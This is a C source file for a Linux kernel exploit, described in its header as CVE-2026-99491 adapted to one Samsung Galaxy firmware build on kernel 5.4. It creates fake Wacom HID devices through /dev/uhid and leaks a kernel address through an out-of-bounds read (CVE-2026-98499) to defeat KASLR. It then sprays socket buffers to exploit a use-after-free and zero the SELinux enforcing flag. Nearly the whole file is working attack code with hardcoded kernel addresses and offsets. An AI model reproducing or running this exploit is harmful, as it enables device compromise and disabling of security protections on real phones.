/*
 * SPDX-License-Identifier: GPL-2.0-only
 * Derived from CVE-2026-99491 (Copyright (C) 2026 woshigenm, GPL-2.0-only),
 * adapted for Linux 5.4.289-qgki on SM-G990U3 (G990U3UESOIZK2).
 */
/*
 * CVE-2026-99491 - 5.4 adaptation: minimal --selinux-only write test.
 * Generated from exploits/CVE-2026-99491/src/exp.c (original repo untouched).
 * Only the wacom UAF write primitive + the CVE-2026-98499 leak are used.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <poll.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#define UHID_BUS_USB      0x03
#define WACOM_VID         0x056a
#define PHYS_COMMON       "uhidpair/99"
#define NAME_TOUCH        "wacom-pair-touch"
#define NAME_PAD          "wacom-pair-pad"
#define NAME_ANCHOR       "wacom-anchor"
#define MAXEV             256

/* --- 5.4 link-time constants (G990U3UESOIZK2) ----------------------- */
#define LINKED_WORKER_CFI  0xffffffc0117c3c94ULL /* uhid_device_add_worker.cfi_jt */
#define SELINUX_STATE_LINK 0xffffffc013290000ULL
#define SELINUX_ENF_OFF    0x1                   /* hipotesis a validar */
#define SELINUX_ENF_LINK   0xffffffc013449414ULL /* avc_denied usa esta global */
#define IDX_TEXT_LO        2284
#define IDX_TEXT_HI        2285
#define UHID_WAITQ_SELF    0x1168ULL

/* --- input_dev offsets, 5.4 disasm ---------------------------------- */
#define DEV_EVBIT        40
#define DEV_SWBIT        200
#define DEV_SW           464
#define DEV_EVENT        496
#define DEV_GRAB         504
#define DEV_EVENT_LOCK   512
#define DEV_NUM_VALS     1512   /* 0x5e8 (was 1520 in 5.15) */
#define DEV_MAX_VALS     1516   /* 0x5ec (was 1524 in 5.15) */
#define DEV_VALS         1520   /* 0x5f0 (was 1528 in 5.15) */

#define SPRAY_LEN  1664UL
#define SPRAY_PAIRS 24
#define EXPECT_VALUE ((14u << 16) | 5u)

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[64];
    size_t rlen;
    char node[32];
};

static int spray_fd[SPRAY_PAIRS][2];

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    return -1;
}

static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0)
        return -1;
    return read_msc_serial(evfd, val, 500);
}

static int spray_setup(void) {
    int rcv = 1048576;
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    long per_cpu = n / 8;
    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}

static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }
    }
}

static int anchor_create(struct anchor *a, unsigned index) {
    char old[MAXEV][16];
    int nold = list_events(old);
    a->rlen = gen_rdesc(index, a->rdesc);
    a->fd = uhid_open();
    if (a->fd < 0)
        return -1;
    if (uhid_create(a->fd, NAME_ANCHOR, NULL, 0x2200 + index, a->rdesc,
                    a->rlen) < 0)
        return -1;
    /* hid-wacom probe + input registration runs asynchronously and can
     * take longer than a second under load. */
    if (find_new_event(old, nold, a->node, sizeof(a->node), 9000) < 0) {
        fprintf(stderr, "[-] no evdev node for anchor index %u\n", index);
        return -1;
    }
    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        perror("open evdev");
        return -1;
    }
    if (!pump_until_start(a->fd, now_ms() + 9000)) {
        fprintf(stderr, "[-] probe did not start (index %u)\n", index);
        return -1;
    }
    pump_drain(a->fd, now_ms() + 1000);
    return 0;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

static int leak_word(unsigned index, unsigned *val) {
    struct anchor a = { .fd = -1, .evfd = -1 };
    if (anchor_create(&a, index) < 0) {
        anchor_close(&a);
        return -1;
    }
    int rc = leak_read(a.fd, a.evfd, NULL, 1, val);
    anchor_close(&a);
    return rc;
}

static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + 0x1d0, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    if (!spray_buf)
        return -1;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    uhid_destroy(fd_t);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_spread(spray_n, spread_ms, spray_buf);
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(150000);
    rc = 0;
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}


/* --- selinux-only driver --------------------------------------------- */
static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s [--selinux-only] [--enforcing-global] [--zero] [--spray N] "
        "[--spread MS]\n", p);
}

int main(int argc, char **argv) {
    long spray_n = 1024;
    long spread_ms = 45;
    int zero = 1;          /* default: eight clean zero bytes */
    int enforc_global = 0; /* default: selinux_state + 1 (as requested) */

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--selinux-only")) {
            continue;
        } else if (!strcmp(argv[i], "--enforcing-global")) {
            enforc_global = 1;
        } else if (!strcmp(argv[i], "--zero")) {
            zero = 1;
        } else if (!strcmp(argv[i], "--fixed")) {
            zero = 0;
        } else if (!strcmp(argv[i], "--spray") && i + 1 < argc) {
            spray_n = atol(argv[++i]);
        } else if (!strcmp(argv[i], "--spread") && i + 1 < argc) {
            spread_ms = atol(argv[++i]);
        } else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            usage(argv[0]);
            return 0;
        } else {
            usage(argv[0]);
            return 2;
        }
    }

    /* 1. KASLR leak through the wacom OOB (CVE-2026-98499, 5.4 indices). */
    unsigned lo = 0, hi = 0;
    int leak_ok = 0;
    for (int a = 0; a < 4 && !leak_ok; a++) {
        if (a) usleep(200000);
        if (leak_word(IDX_TEXT_LO, &lo) == 0 &&
            leak_word(IDX_TEXT_HI, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) {
        fprintf(stderr, "[-] KASLR leak failed\n");
        return 1;
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - LINKED_WORKER_CFI;
    printf("[+] worker.func(CFI thunk) = %#llx\n", worker);
    printf("[+] slide = %#llx (%s)\n", slide,
           (slide % 0x1000ULL) == 0 ? "4KB aligned" : "NOT 4KB aligned");
    if ((worker >> 48) != 0xffff || (slide % 0x1000ULL) != 0) {
        fprintf(stderr, "[-] invalid slide, aborting write\n");
        return 1;
    }

    /* 2. Target. Default = selinux_state->enforcing. */
    unsigned long long link = enforc_global ? SELINUX_ENF_LINK
                                            : SELINUX_STATE_LINK + SELINUX_ENF_OFF;
    unsigned long long target = link + slide;
    printf("[+] target = %#llx (link %#llx + slide %#llx)%s%s\n",
           target, link, slide, enforc_global ? " [selinux_enforcing global]" : "",
           zero ? " [zero write]" : " [fixed word 05 00 0e 00 ...]");

    /* 3. UAF write through the reclaimed input_dev. */
    if (spray_setup() < 0)
        return 1;
    int rc = zero ? direct_uaf_write_syn(target, spray_n, spread_ms)
                  : direct_uaf_write(target, spray_n, spread_ms);
    spray_release();
    if (rc < 0) {
        fprintf(stderr, "[-] UAF write failed\n");
        return 1;
    }
    printf("[+] UAF write dispatched at %#llx\n", target);
    return 0;
}
